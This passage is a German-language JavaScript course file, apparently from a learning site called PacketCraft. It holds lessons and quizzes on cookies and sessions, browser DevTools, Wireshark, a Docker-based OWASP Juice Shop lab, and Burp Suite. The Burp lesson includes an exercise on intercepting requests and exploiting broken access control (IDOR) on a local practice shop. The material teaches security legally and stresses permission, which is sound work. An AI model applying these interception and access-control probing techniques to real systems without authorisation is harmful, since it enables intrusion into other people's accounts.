import { analogy, note, warn, deep, os, todo } from './blocks.js';

// Kurse „Web verstehen“ und „Security-Praxis“ (gleiche ids wie websec.en.js)
export const WEBSEC_DE = [
  /* ============================================================ */
  {
    id: 'web-sessions', level: 'web', icon: '🍪', color: '#ff5c9a', minutes: 14,
    title: 'Cookies, Sessions & Login',
    summary: 'Wie eine Website sich merkt, dass du eingeloggt bist – und wie Angreifer genau das ausnutzen.',
    body: `
<h2 id="stateless">HTTP hat kein Gedächtnis</h2>
<p>Jede HTTP-Anfrage steht für sich allein (siehe Lektion „HTTP &amp; TLS“). Der Server weiß bei der zweiten Anfrage nicht mehr, dass du eben noch da warst. Trotzdem bleibt dein Warenkorb voll und du bleibst eingeloggt. Wie geht das?</p>
${analogy('Du gibst im Theater deine Jacke ab und bekommst eine Marke mit der Nummer 42. Die Garderobe kennt dich nicht – aber sie kennt die 42. Wer die Marke hat, bekommt die Jacke.')}

<h2 id="cookies">Cookies</h2>
<p>Ein <strong>Cookie</strong> ist so eine Marke. Der Server schickt sie mit der Antwort, der Browser legt sie in seine Keksdose und schickt sie bei <em>jeder</em> weiteren Anfrage an diese Website automatisch mit:</p>
<pre class="code"><span class="k">← HTTP/1.1 200 OK</span>
Set-Cookie: session=8f3a91c2; HttpOnly; Secure; SameSite=Lax
<span class="k">→ GET /account HTTP/1.1</span>
Cookie: session=8f3a91c2</pre>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Attribut</th><th>Schützt vor</th></tr>
<tr><td><code>HttpOnly</code></td><td>JavaScript kann den Cookie nicht lesen → XSS kann ihn nicht stehlen</td></tr>
<tr><td><code>Secure</code></td><td>Nur über HTTPS senden → kein Mitlesen im offenen WLAN</td></tr>
<tr><td><code>SameSite=Lax</code></td><td>Nicht bei Anfragen von fremden Seiten mitschicken → schützt vor CSRF</td></tr>
<tr><td><code>Max-Age</code> / <code>Expires</code></td><td>Lebensdauer; ohne sie verschwindet der Cookie beim Schließen des Browsers</td></tr>
</table></div>

<h2 id="sessions">Sessions</h2>
<p>Bei einer <strong>Session</strong> steht im Cookie nur eine lange Zufallszahl, die <em>Session-ID</em>. Was dazugehört (wer du bist, dein Warenkorb), merkt sich der Server. Die ID ist also so viel wert wie dein Passwort: Wer sie hat, <em>ist</em> für den Server du. Das nennt man <strong>Session Hijacking</strong>.</p>
<p>Probier es aus: Log dich ein, öffne dein Konto, und lass dann ein eingeschleustes Skript versuchen, den Cookie zu stehlen – einmal mit und einmal ohne <code>HttpOnly</code>.</p>
<div data-widget="session"></div>

<h2 id="auth">Login richtig gemacht</h2>
<p><strong>Authentifizierung</strong> heißt „Wer bist du?“ (Login). <strong>Autorisierung</strong> heißt „Was darfst du?“ (darfst du die Bestellung Nr. 1234 sehen?). Beides muss <em>der Server</em> prüfen, bei jeder Anfrage.</p>
<ul>
<li><strong>Passwörter niemals im Klartext speichern.</strong> Server speichern nur einen langsamen <em>Hash</em> mit Salt (bcrypt, Argon2). Wird die Datenbank gestohlen, sind die Passwörter nicht sofort lesbar.</li>
<li><strong>Zwei-Faktor-Authentifizierung (2FA/MFA):</strong> Selbst wenn das Passwort geklaut ist, fehlt dem Angreifer der Code vom Handy oder der Hardware-Schlüssel.</li>
<li><strong>Logout löscht die Session auf dem Server</strong>, nicht nur den Cookie im Browser.</li>
</ul>
${note('Viele moderne Apps nutzen statt Session-IDs <strong>Tokens</strong> wie JWT (JSON Web Token). Die enthalten die Daten selbst und sind vom Server signiert. Prinzip gleich: Wer den Token hat, ist eingeloggt.')}

${deep('CSRF: wenn eine fremde Seite in deinem Namen klickt', `
<p>Ohne SameSite würde der Browser deinen Cookie auch mitschicken, wenn <em>evil.example</em> heimlich ein Formular an <em>bank.example/ueberweisen</em> abschickt. Die Bank sähe eine echte, eingeloggte Anfrage. Das ist <strong>Cross-Site Request Forgery</strong>. Schutz: <code>SameSite</code>-Cookies und zusätzlich ein geheimes CSRF-Token in jedem Formular.</p>`)}
${deep('Warum Passwort-Hashes langsam sein müssen', `
<p>Ein normaler Hash wie SHA-256 ist extra schnell: Eine Grafikkarte schafft Milliarden pro Sekunde. Ein Angreifer mit gestohlenen Hashes probiert dann einfach alle Wörterbuch-Passwörter durch. bcrypt und Argon2 sind absichtlich langsam und brauchen viel Speicher, sodass das Raten Jahre statt Minuten dauert. Das <strong>Salt</strong> (Zufallswert pro Benutzer) sorgt dafür, dass gleiche Passwörter verschiedene Hashes haben.</p>`)}
`,
    checks: [
      { after: 'stateless', q: 'Warum braucht eine Website Cookies, um dich eingeloggt zu halten?', a: ['Weil HTTP sich zwischen zwei Anfragen nichts merkt', 'Weil TLS das verlangt', 'Weil der Browser sonst abstürzt'], c: 0, why: 'HTTP ist zustandslos. Der Cookie verbindet die einzelnen Anfragen mit deiner Sitzung.' },
      { after: 'cookies', q: 'Welches Attribut verhindert, dass JavaScript den Cookie lesen kann?', a: ['HttpOnly', 'Secure', 'Max-Age'], c: 0, why: 'HttpOnly versteckt den Cookie vor document.cookie. Secure regelt nur, dass er nur über HTTPS reist.' },
      { after: 'sessions', q: 'Ein Angreifer hat deine Session-ID. Was kann er?', a: ['Sich als du ausgeben, ohne dein Passwort zu kennen', 'Nur deinen Benutzernamen sehen', 'Nichts, er braucht auch das Passwort'], c: 0, why: 'Für den Server ist die Session-ID der Beweis, dass du eingeloggt bist.' },
      { after: 'auth', q: 'Wie sollte ein Server Passwörter speichern?', a: ['Als langsamen Hash mit Salt (z. B. Argon2)', 'Verschlüsselt mit einem Schlüssel', 'Im Klartext, aber in einer geschützten Datenbank'], c: 0, why: 'Ein Hash lässt sich nicht zurückrechnen. Langsam und gesalzen macht ihn auch gegen Durchprobieren robust.' },
    ],
    quiz: [
      { q: 'Was ist der Unterschied zwischen Authentifizierung und Autorisierung?', a: ['Kein Unterschied', 'Authentifizierung prüft, wer du bist; Autorisierung, was du darfst', 'Autorisierung ist der Login, Authentifizierung der Logout', 'Authentifizierung macht der Browser, Autorisierung der Server'], c: 1, why: 'Erst „wer?“, dann „darf er das?“. Beides prüft der Server.' },
      { q: 'Warum sollte ein Logout die Session auf dem Server löschen?', a: ['Damit eine gestohlene Kopie des Cookies wertlos wird', 'Damit der Browser schneller wird', 'Wegen der Cookie-Banner', 'Muss er nicht'], c: 0, why: 'Löscht nur der Browser den Cookie, funktioniert eine gestohlene Kopie weiter.' },
      { q: 'Welches Cookie-Attribut hilft gegen CSRF?', a: ['HttpOnly', 'SameSite', 'Path', 'Domain'], c: 1, why: 'SameSite verhindert, dass der Cookie bei Anfragen von fremden Seiten mitgeschickt wird.' },
      { q: 'Was schützt dein Konto, wenn dein Passwort in einem Datenleck auftaucht?', a: ['Ein langes Passwort', 'Zwei-Faktor-Authentifizierung', 'HttpOnly', 'Inkognito-Modus'], c: 1, why: 'Mit 2FA fehlt dem Angreifer der zweite Faktor, auch wenn er das Passwort kennt.' },
    ],
  },
  /* ============================================================ */
  {
    id: 'web-devtools', level: 'web', icon: '🛠️', color: '#ff5c9a', minutes: 12,
    title: 'Browser-Entwicklertools',
    summary: 'Jede Anfrage, jeden Cookie und jedes Skript einer Website selbst ansehen – am Beispiel von PacketCraft.',
    body: `
<h2 id="open">Die DevTools öffnen</h2>
<p>Jeder Desktop-Browser hat eingebaute <strong>Entwicklertools</strong>. Damit siehst du, was eine Website wirklich tut: welche Anfragen sie schickt, was sie speichert und welche Fehler auftreten. Für Security-Leute ist das das erste Werkzeug, noch vor Burp.</p>
${os({
  win: `<p><b>Chrome, Edge, Firefox:</b> <kbd>F12</kbd> oder <kbd>Strg</kbd>+<kbd>Umschalt</kbd>+<kbd>I</kbd>. Rechtsklick auf ein Element → „Untersuchen“ springt direkt zum HTML.</p>`,
  mac: `<p><b>Chrome, Edge, Firefox:</b> <kbd>⌘</kbd>+<kbd>⌥</kbd>+<kbd>I</kbd>.</p><p><b>Safari:</b> erst einschalten unter Safari → Einstellungen → Erweitert → „Funktionen für Webentwickler anzeigen“. Danach ebenfalls <kbd>⌘</kbd>+<kbd>⌥</kbd>+<kbd>I</kbd>.</p>`,
  linux: `<p><b>Chrome, Chromium, Firefox:</b> <kbd>F12</kbd> oder <kbd>Strg</kbd>+<kbd>Umschalt</kbd>+<kbd>I</kbd>.</p>`,
})}
${note('Auf dem Handy gibt es keine DevTools. Mach diese Lektion am Computer – oder lies sie jetzt und probier es später.')}

<h2 id="network">Der Netzwerk-Tab</h2>
<p>Öffne den Tab <strong>Network</strong> (Netzwerk) und lade die Seite neu. Jede Zeile ist eine HTTP-Anfrage. Klick eine an und du siehst:</p>
<ul>
<li><strong>Headers:</strong> Methode, URL, Statuscode, alle Request- und Response-Header (auch <code>Cookie</code> und <code>Set-Cookie</code>).</li>
<li><strong>Response / Preview:</strong> was der Server zurückgeschickt hat.</li>
<li><strong>Timing:</strong> wie lange DNS, Verbindungsaufbau, TLS und Warten gedauert haben.</li>
</ul>
<p>Nützliche Häkchen: „Preserve log“ (Log beim Seitenwechsel behalten) und „Disable cache“. Per Rechtsklick → „Copy as cURL“ kopierst du eine Anfrage als Terminal-Befehl.</p>
${analogy('Der Netzwerk-Tab ist die Postausgangs- und Eingangsliste deines Browsers: jeder Brief mit Absender, Empfänger, Inhalt und Zustellzeit.')}

<h2 id="storage">Speicher: Cookies und Local Storage</h2>
<p>Im Tab <strong>Application</strong> (Chrome/Edge) bzw. <strong>Storage</strong> (Firefox) siehst du alles, was eine Website in deinem Browser ablegt. PacketCraft speichert deinen Fortschritt zum Beispiel im <em>Local Storage</em> unter dem Schlüssel <code>packetcraft.v2</code>: XP, Serie, erledigte Lektionen.</p>
${warn('Alles, was im Browser liegt, kann der Nutzer ändern. Trägst du dir dort 99 999 XP ein, glaubt PacketCraft dir das – es ist ja dein eigener Fortschritt. Eine Bank, die deinen Kontostand im Browser speichert und ihm glaubt, hätte ein riesiges Problem. Regel: <b>Der Server darf dem Client nie vertrauen.</b>')}

<h2 id="console">Die Konsole</h2>
<p>Im Tab <strong>Console</strong> kannst du JavaScript direkt in der Seite ausführen:</p>
<pre class="code"><span class="k">&gt;</span> document.cookie                      <span class="c">// Cookies ohne HttpOnly</span>
<span class="k">&gt;</span> localStorage.getItem('packetcraft.v2')
<span class="k">&gt;</span> document.querySelectorAll('a').length  <span class="c">// wie viele Links hat die Seite?</span></pre>
${warn('Fügt dir jemand Code zum „Einfügen in die Konsole“ für einen Gratis-Vorteil, ist das fast immer ein Angriff (Self-XSS): Der Code läuft mit deinem Login und kann z. B. dein Konto übernehmen.')}

<h2 id="tasks">Deine Aufgaben</h2>
${todo('devtools', ['DevTools auf dieser Seite geöffnet', 'Im Netzwerk-Tab die Seite neu geladen und eine Anfrage mit Status 200 angeklickt', 'Den Local-Storage-Eintrag <code>packetcraft.v2</code> gefunden', 'In der Konsole <code>location.hostname</code> ausgeführt', 'Auf <a href="http://neverssl.com" target="_blank" rel="noopener">neverssl.com</a> eine Anfrage ohne HTTPS angesehen'])}

${deep('Elemente-Tab: HTML live ändern', `
<p>Im Tab <strong>Elements</strong> (Inspektor) kannst du jedes HTML-Element ändern, z. B. einen Preis im Shop oder ein <code>disabled</code>-Attribut an einem Knopf entfernen. Das ändert nur <em>deine</em> Ansicht. Prüft der Server aber nicht nach, ob der Knopf wirklich gedrückt werden durfte, hast du eine Lücke gefunden. Genau so beginnen viele Bug-Bounty-Funde.</p>`)}
`,
    checks: [
      { after: 'open', q: 'Wie öffnest du die DevTools in Chrome unter Windows?', a: ['F12', 'Strg + D', 'Alt + F4'], c: 0, why: 'F12 oder Strg+Umschalt+I. Auf dem Mac ⌘+⌥+I.' },
      { after: 'network', q: 'Wo siehst du den Statuscode einer Anfrage?', a: ['Im Netzwerk-Tab unter Headers', 'In der Konsole', 'Im Local Storage'], c: 0, why: 'Der Netzwerk-Tab zeigt jede Anfrage mit Methode, URL, Status und Headern.' },
      { after: 'storage', q: 'Eine Website speichert deinen Rabatt im Local Storage und vertraut ihm. Was ist das Problem?', a: ['Der Nutzer kann den Wert einfach ändern', 'Local Storage ist zu klein', 'Gar keins'], c: 0, why: 'Alles im Browser steht unter Kontrolle des Nutzers. Wichtige Werte muss der Server prüfen.' },
    ],
    quiz: [
      { q: 'Welcher DevTools-Tab zeigt Cookies und Local Storage?', a: ['Console', 'Application bzw. Storage', 'Performance', 'Sources'], c: 1, why: 'In Chrome heißt er Application, in Firefox Storage.' },
      { q: 'Was macht „Copy as cURL“?', a: ['Kopiert die Anfrage als Terminal-Befehl', 'Kopiert die Website', 'Löscht den Cache', 'Speichert ein Bildschirmfoto'], c: 0, why: 'So kannst du eine Anfrage im Terminal exakt nachbauen und verändern.' },
      { q: 'Jemand schreibt: „Füg diesen Code in die Konsole ein, dann bekommst du Gratis-Münzen.“ Was ist das?', a: ['Ein netter Trick', 'Ein Angriff (Self-XSS), der mit deinem Login Code ausführt', 'Ein Browser-Update', 'Harmlos, weil es nur die Konsole ist'], c: 1, why: 'Code in der Konsole läuft mit allen Rechten der eingeloggten Seite.' },
      { q: 'Warum funktionieren Entwicklertools nicht auf dem Handy-Browser?', a: ['Mobile Browser haben sie nicht eingebaut', 'Sie sind dort verboten', 'Handys nutzen kein HTTP', 'Sie funktionieren genauso'], c: 0, why: 'Man kann ein Handy zwar per USB mit den DevTools am Computer verbinden, eingebaut sind sie dort aber nicht.' },
    ],
  },
  /* ============================================================ */
  {
    id: 'wireshark', level: 'web', icon: '🦈', color: '#ff5c9a', minutes: 15,
    title: 'Wireshark: deinen eigenen Verkehr mitschneiden',
    summary: 'Echte Pakete deines Rechners aufzeichnen und filtern: DNS, TCP-Handshake, HTTP und was TLS verbirgt.',
    body: `
<h2 id="what">Was Wireshark macht</h2>
<p><strong>Wireshark</strong> zeichnet jedes Paket auf, das deine Netzwerkkarte sendet oder empfängt, und zerlegt es Schicht für Schicht: Ethernet, IP, TCP, HTTP. Alles, was du in den anderen Lektionen gelernt hast, siehst du hier in echt. Im Spiel <a href="#/play/sniffer">Packet Sniffer</a> hast du das schon im Kleinen geübt.</p>
${warn('Zeichne nur Verkehr auf, der dir gehört: dein Rechner, dein Heimnetz. In fremden Netzen (Schule, Firma, Café) ist das Mitschneiden ohne Erlaubnis verboten.')}

<h2 id="install">Installieren</h2>
${os({
  win: `<p>Lade den Installer von <a href="https://www.wireshark.org/download.html" target="_blank" rel="noopener">wireshark.org</a>. Während der Installation <b>Npcap</b> mitinstallieren lassen – das ist der Treiber, der Pakete abgreift.</p>`,
  mac: `<p>Lade das <code>.dmg</code> von <a href="https://www.wireshark.org/download.html" target="_blank" rel="noopener">wireshark.org</a> (Apple Silicon oder Intel). Im geöffneten Image zusätzlich <b>„Install ChmodBPF“</b> ausführen, sonst darf Wireshark nicht mitschneiden.</p>`,
  linux: `<pre class="code"><span class="k">$</span> sudo apt install wireshark          <span class="c"># Frage „Nicht-Superuser erlauben?“ mit Ja beantworten</span>
<span class="k">$</span> sudo usermod -aG wireshark $USER    <span class="c"># danach einmal ab- und wieder anmelden</span></pre>`,
})}

<h2 id="capture">Dein erster Mitschnitt</h2>
<ol>
<li>Wireshark öffnen, die aktive Schnittstelle doppelklicken (die mit der zappelnden Linie, meist WLAN oder Ethernet).</li>
<li>Im Browser eine Seite öffnen, z. B. <code>http://neverssl.com</code>.</li>
<li>Oben auf das rote Quadrat klicken, um zu stoppen.</li>
</ol>
<p>Jetzt hast du Tausende Pakete. Der Trick ist der <strong>Anzeigefilter</strong> in der Leiste oben:</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Filter</th><th>Zeigt</th></tr>
<tr><td><code>dns</code></td><td>alle DNS-Anfragen und -Antworten</td></tr>
<tr><td><code>http</code></td><td>unverschlüsseltes HTTP</td></tr>
<tr><td><code>tcp.port == 443</code></td><td>HTTPS-Verkehr</td></tr>
<tr><td><code>ip.addr == 192.168.1.1</code></td><td>alles von oder zu dieser IP</td></tr>
<tr><td><code>tcp.flags.syn == 1 &amp;&amp; tcp.flags.ack == 0</code></td><td>nur Verbindungsanfänge (erstes SYN)</td></tr>
<tr><td><code>tls.handshake.extensions_server_name</code></td><td>welche Domains per HTTPS aufgerufen wurden</td></tr>
</table></div>

<h2 id="follow">Einer Unterhaltung folgen</h2>
<p>Rechtsklick auf ein HTTP-Paket → <strong>Folgen → TCP-Stream</strong>. Wireshark setzt die ganze Unterhaltung zusammen: deine Anfrage in Rot, die Antwort des Servers in Blau. Bei <code>neverssl.com</code> kannst du das komplette HTML lesen – genau wie jeder andere im selben offenen WLAN.</p>
<p>Mach dasselbe mit einer HTTPS-Seite: Du siehst den TCP-Handshake, den TLS-Handshake und dann nur noch „Application Data“ – unlesbar. Aber der <strong>Domainname</strong> steht im Klartext im TLS-<em>Client Hello</em> (SNI). Deshalb weiß dein WLAN-Betreiber, <em>welche</em> Seiten du besuchst, aber nicht, <em>was</em> du dort tust.</p>
${analogy('HTTPS ist ein verschlossener Briefumschlag: Der Briefträger sieht die Adresse, aber nicht den Brief.')}

<h2 id="tasks">Deine Aufgaben</h2>
${todo('wireshark', ['Wireshark installiert und einen Mitschnitt gestartet', 'Mit dem Filter <code>dns</code> die DNS-Anfrage für eine Website gefunden', 'Den TCP-Handshake (SYN, SYN-ACK, ACK) einer Verbindung entdeckt', 'Bei neverssl.com dem TCP-Stream gefolgt und HTML gelesen', 'Bei einer HTTPS-Seite den Domainnamen im Client Hello gefunden'])}

${deep('Mitschnitt-Filter vs. Anzeigefilter', `
<p>Anzeigefilter (oben) blenden nur aus, aufgezeichnet wird alles. <strong>Mitschnitt-Filter</strong> (vor dem Start, BPF-Syntax wie bei tcpdump) zeichnen gar nicht erst alles auf, z. B. <code>port 53</code> oder <code>host 192.168.1.20</code>. Auf vielbeschäftigten Leitungen spart das Speicher. Auf Servern ohne Oberfläche nimmt man <code>sudo tcpdump -i eth0 -w mitschnitt.pcap port 443</code> und öffnet die Datei später in Wireshark.</p>`)}
${deep('TLS-Verkehr entschlüsseln (deinen eigenen)', `
<p>Browser können die Sitzungsschlüssel in eine Datei schreiben, wenn die Umgebungsvariable <code>SSLKEYLOGFILE</code> gesetzt ist. Trägst du diese Datei in Wireshark ein (Einstellungen → Protocols → TLS), siehst du auch HTTPS im Klartext – aber nur für deinen eigenen Browser, weil nur du die Schlüssel hast.</p>`)}
`,
    checks: [
      { after: 'what', q: 'Wann darfst du Netzwerkverkehr mitschneiden?', a: ['Im eigenen Netz bzw. mit ausdrücklicher Erlaubnis', 'In jedem offenen WLAN', 'Immer, wenn man nur zuschaut'], c: 0, why: 'Fremden Verkehr abzufangen ist strafbar. Übe an deinen eigenen Geräten.' },
      { after: 'capture', q: 'Mit welchem Anzeigefilter siehst du nur Verkehr von und zu 10.0.0.5?', a: ['ip.addr == 10.0.0.5', 'host = 10.0.0.5', 'dns 10.0.0.5'], c: 0, why: 'ip.addr passt auf Quell- oder Zieladresse.' },
      { after: 'follow', q: 'Was sieht jemand im selben WLAN, wenn du eine HTTPS-Seite besuchst?', a: ['Den Domainnamen, aber nicht den Inhalt', 'Alles, auch Passwörter', 'Gar nichts'], c: 0, why: 'Die Domain steht im SNI des TLS-Handshakes im Klartext, der Inhalt ist verschlüsselt.' },
    ],
    quiz: [
      { q: 'Welches Paketmuster ist ein TCP-Verbindungsaufbau?', a: ['SYN, SYN-ACK, ACK', 'GET, 200, FIN', 'DNS-Anfrage, DNS-Antwort', 'ARP, ARP-Antwort'], c: 0, why: 'Der Drei-Wege-Handshake aus der Lektion „TCP & UDP“.' },
      { q: 'Wozu dient „Folgen → TCP-Stream“?', a: ['Es setzt eine ganze Unterhaltung lesbar zusammen', 'Es blockiert die Verbindung', 'Es beschleunigt die Aufzeichnung', 'Es entschlüsselt TLS'], c: 0, why: 'Die einzelnen Pakete werden zu Anfrage und Antwort zusammengefügt.' },
      { q: 'Was brauchst du unter Windows, damit Wireshark Pakete aufzeichnen kann?', a: ['Npcap', 'WSL', 'Docker', 'Administrator-Konto bei Google'], c: 0, why: 'Npcap ist der Treiber, der Pakete an Wireshark weitergibt.' },
      { q: 'Wie zeichnest du auf einem Server ohne Oberfläche Pakete auf?', a: ['Mit tcpdump und öffnest die .pcap später in Wireshark', 'Gar nicht', 'Mit ping', 'Mit dem Browser'], c: 0, why: 'tcpdump schreibt dasselbe pcap-Format, das Wireshark lesen kann.' },
    ],
  },
  /* ============================================================ */
  {
    id: 'hack-lab', level: 'security', icon: '🧪', color: '#8b7bff', minutes: 15,
    title: 'Legal hacken: dein eigenes Labor',
    summary: 'Was erlaubt ist und was nicht – und wie du mit Docker den absichtlich verwundbaren OWASP Juice Shop startest.',
    body: `
<h2 id="law">Erst die Regeln</h2>
<p>Hacking-Wissen ist wie ein Dietrich: Für die eigene Tür völlig in Ordnung, für die Tür des Nachbarn eine Straftat. In Deutschland stellen die §§ 202a–202c StGB das unbefugte Eindringen in fremde Systeme, das Abfangen von Daten und schon die Vorbereitung dazu unter Strafe. Andere Länder haben ähnliche Gesetze.</p>
<ul>
<li>✅ Eigene Rechner, VMs und absichtlich verwundbare Übungs-Apps</li>
<li>✅ Plattformen wie TryHackMe, Hack The Box, PortSwigger Academy – die laden dich ausdrücklich ein</li>
<li>✅ Bug-Bounty-Programme, aber nur im beschriebenen <em>Scope</em></li>
<li>❌ Die Schul-Website, der Router des Nachbarn, „nur mal schauen“ bei einer Firma</li>
</ul>
${warn('„Ich wollte nur zeigen, dass es unsicher ist“ schützt nicht vor einer Anzeige. Ohne schriftliche Erlaubnis: Finger weg. Findest du zufällig eine Lücke, melde sie über die offizielle Sicherheitsadresse der Firma (oft in <code>/.well-known/security.txt</code>), ohne sie weiter auszunutzen.')}

<h2 id="docker">Docker in zwei Minuten</h2>
<p><strong>Docker</strong> startet fertige Programme in Containern (mehr dazu in der Lektion „Docker- &amp; Kubernetes-Netzwerke“). Statt eine verwundbare App mühsam zu installieren, lädst du sie mit einem Befehl und wirfst sie danach ebenso schnell weg.</p>
${os({
  win: `<p>Installiere <a href="https://www.docker.com/products/docker-desktop/" target="_blank" rel="noopener">Docker Desktop</a>. Es richtet dabei WSL 2 ein und verlangt einmal einen Neustart. Danach Docker Desktop starten und PowerShell öffnen.</p>`,
  mac: `<p>Installiere <a href="https://www.docker.com/products/docker-desktop/" target="_blank" rel="noopener">Docker Desktop</a> – die Version für Apple Silicon bzw. Intel. Starten, warten bis der Wal oben in der Menüleiste ruhig ist, dann das Terminal öffnen.</p>`,
  linux: `<pre class="code"><span class="k">$</span> sudo apt install docker.io
<span class="k">$</span> sudo usermod -aG docker $USER   <span class="c"># danach ab- und wieder anmelden</span>
<span class="k">$</span> docker run hello-world          <span class="c"># Test</span></pre><p>Das geht auch prima in deiner Ubuntu-VM aus der Linux-Lektion – dann ist das Labor doppelt abgeschottet.</p>`,
})}

<h2 id="juice">Den Juice Shop starten</h2>
<p>Der <strong>OWASP Juice Shop</strong> ist ein Online-Shop, der absichtlich über 100 Sicherheitslücken enthält. Er ist <em>die</em> Übungs-App der Security-Welt:</p>
<pre class="code"><span class="k">$</span> docker run --rm -p 127.0.0.1:3000:3000 bkimminich/juice-shop</pre>
<p>Dann im Browser <code>http://localhost:3000</code> öffnen. Beenden mit <kbd>Strg</kbd>+<kbd>C</kbd>, durch <code>--rm</code> ist danach alles wieder weg.</p>
${note('<code>127.0.0.1:3000</code> statt nur <code>3000</code> ist Absicht: So ist der verwundbare Shop nur auf deinem eigenen Rechner erreichbar und nicht für jeden in deinem WLAN.')}
${analogy('Der Juice Shop ist ein Übungsdummy beim Kampfsport: Er ist dafür gebaut, getroffen zu werden.')}

<h2 id="score">Die erste Herausforderung</h2>
<p>Der Juice Shop hat eine versteckte <strong>Score-Board</strong>-Seite, die alle Herausforderungen auflistet. Sie zu finden ist schon die erste! Tipp: Schau in den DevTools (Tab „Sources“ bzw. „Debugger“) in die JavaScript-Dateien und such nach „score“. Oder rate die URL.</p>
${todo('juice', ['Docker installiert und <code>docker run hello-world</code> lief', 'Juice Shop mit <code>-p 127.0.0.1:3000:3000</code> gestartet', '<code>http://localhost:3000</code> im Browser geöffnet', 'Das Score-Board gefunden', 'Den Juice Shop mit <kbd>Strg</kbd>+<kbd>C</kbd> beendet'])}

${deep('Weitere Übungsziele', `
<p>Ist der Juice Shop durch, gibt es mehr: <strong>DVWA</strong> (Damn Vulnerable Web App, klassische PHP-Lücken), <strong>WebGoat</strong> (Java, mit Lektionen), und für ganze Rechner die VMs von <strong>VulnHub</strong> oder die Maschinen auf <strong>Hack The Box</strong>. Alle sind ausdrücklich dafür gemacht, angegriffen zu werden.</p>`)}
`,
    checks: [
      { after: 'law', q: 'Darfst du die Website deiner Schule auf Lücken testen, wenn du nichts kaputt machst?', a: ['Nein, nicht ohne schriftliche Erlaubnis', 'Ja, wenn du nichts änderst', 'Ja, Schulen sind öffentlich'], c: 0, why: 'Schon der unbefugte Zugriff ist strafbar, egal mit welcher Absicht.' },
      { after: 'docker', q: 'Warum Docker für ein Übungslabor?', a: ['Die App ist mit einem Befehl da und danach rückstandslos weg', 'Docker macht Apps sicher', 'Docker ist ein Virenscanner'], c: 0, why: 'Container sind schnell gestartet und gelöscht. Sicher machen sie die verwundbare App aber nicht.' },
      { after: 'juice', q: 'Warum startet man den Juice Shop mit -p 127.0.0.1:3000:3000?', a: ['Damit nur der eigene Rechner ihn erreicht', 'Damit er schneller lädt', 'Weil Port 3000 sonst verboten ist'], c: 0, why: 'Ohne 127.0.0.1 lauscht der Port auf allen Schnittstellen, also auch im WLAN.' },
    ],
    quiz: [
      { q: 'Was ist der OWASP Juice Shop?', a: ['Ein echter Online-Shop', 'Eine absichtlich verwundbare Übungs-App', 'Ein Virenscanner', 'Eine Firewall'], c: 1, why: 'Er wurde gebaut, um Web-Angriffe legal zu üben.' },
      { q: 'Du findest zufällig eine Lücke bei einer Firma. Was ist richtig?', a: ['Ausnutzen, um es zu beweisen', 'Auf Social Media posten', 'Über die offizielle Sicherheitsadresse melden, nicht weiter ausnutzen', 'Daten herunterladen als Beweis'], c: 2, why: 'Verantwortungsvolle Offenlegung (Responsible Disclosure): melden, nicht ausnutzen.' },
      { q: 'Was bewirkt `--rm` bei docker run?', a: ['Der Container wird nach dem Beenden gelöscht', 'Er löscht alle Dateien auf dem Rechner', 'Er startet als root', 'Er entfernt die Netzwerkverbindung'], c: 0, why: 'So bleiben keine alten Container zurück.' },
      { q: 'Wo findest du bei vielen Firmen die Kontaktadresse für Sicherheitsmeldungen?', a: ['/.well-known/security.txt', '/robots.txt', '/admin', '/etc/passwd'], c: 0, why: 'security.txt ist ein Standard (RFC 9116) für genau diesen Zweck.' },
    ],
  },
  /* ============================================================ */
  {
    id: 'burp', level: 'security', icon: '🕵️', color: '#8b7bff', minutes: 15,
    title: 'Burp Suite: Anfragen abfangen',
    summary: 'Ein Proxy zwischen Browser und Server: Anfragen anhalten, lesen, ändern und erneut schicken.',
    body: `
<h2 id="proxy">Die Idee: ein Proxy in der Mitte</h2>
<p><strong>Burp Suite</strong> setzt sich als <em>Proxy</em> zwischen deinen Browser und den Server. Jede Anfrage geht erst durch Burp. Dort kannst du sie anhalten, lesen und verändern, bevor sie weitergeht. Das ist ein „Man in the Middle“ – nur dass du selbst in der Mitte sitzt.</p>
${analogy('Stell dir vor, jeder Brief, den du abschickst, landet erst auf deinem eigenen Schreibtisch. Du darfst ihn öffnen, etwas durchstreichen und neu zukleben. Genau das tut Burp mit HTTP-Anfragen.')}
<p>Warum ist das so mächtig? Die Website prüft vielleicht im Browser, dass du nur 1 bis 10 Artikel bestellen darfst. Aber in Burp schickst du einfach <code>-5</code>. Wenn der Server das nicht <em>selbst</em> prüft, hast du eine Lücke.</p>

<h2 id="setup">Einrichten</h2>
<ol>
<li><a href="https://portswigger.net/burp/communitydownload" target="_blank" rel="noopener">Burp Suite Community Edition</a> herunterladen und installieren (kostenlos, für Windows, Mac und Linux).</li>
<li>Starten → „Temporary project“ → „Use Burp defaults“.</li>
<li>Tab <strong>Proxy</strong> → <strong>Intercept</strong> → <strong>Open browser</strong>. Das öffnet einen eingebauten Chromium, der schon richtig eingestellt ist – kein Zertifikat-Gefummel nötig.</li>
<li>Juice Shop starten (letzte Lektion) und in diesem Browser <code>http://localhost:3000</code> öffnen.</li>
</ol>

<h2 id="intercept">Abfangen und ändern</h2>
<p>Schalte <strong>Intercept on</strong> ein und log dich im Juice Shop mit irgendwas ein. Burp hält die Anfrage an:</p>
<pre class="code"><span class="k">POST /rest/user/login HTTP/1.1</span>
Host: localhost:3000
Content-Type: application/json

{"email":"test@test.de","password":"geheim"}</pre>
<p>Du kannst den Text jetzt direkt ändern und dann auf <strong>Forward</strong> klicken. Mit <strong>Drop</strong> wird die Anfrage verworfen. Danach Intercept wieder ausschalten, sonst hängt jede Seite.</p>

<h2 id="repeater">Repeater: dieselbe Anfrage 100-mal</h2>
<p>Im Tab <strong>HTTP history</strong> stehen alle Anfragen. Rechtsklick → <strong>Send to Repeater</strong> (<kbd>Strg</kbd>/<kbd>⌘</kbd>+<kbd>R</kbd>). Im Repeater änderst du die Anfrage und schickst sie mit <strong>Send</strong> beliebig oft – rechts siehst du sofort die Antwort.</p>
<p><strong>Übung „fremder Warenkorb“:</strong> Leg dir im Juice Shop ein Konto an, leg etwas in den Warenkorb und öffne ihn. In der History findest du <code>GET /rest/basket/6</code> (die Zahl ist deine Warenkorb-ID). Schick sie in den Repeater und ändere die Zahl auf <code>1</code>. Siehst du den Warenkorb eines anderen Kunden? Dann hast du gerade <strong>Broken Access Control</strong> gefunden – die Nummer eins der OWASP Top 10.</p>
${note('Diese Art Lücke heißt auch <strong>IDOR</strong> (Insecure Direct Object Reference): Der Server liefert ein Objekt nur anhand seiner ID aus, ohne zu prüfen, ob es dir gehört.')}

<h2 id="tasks">Deine Aufgaben</h2>
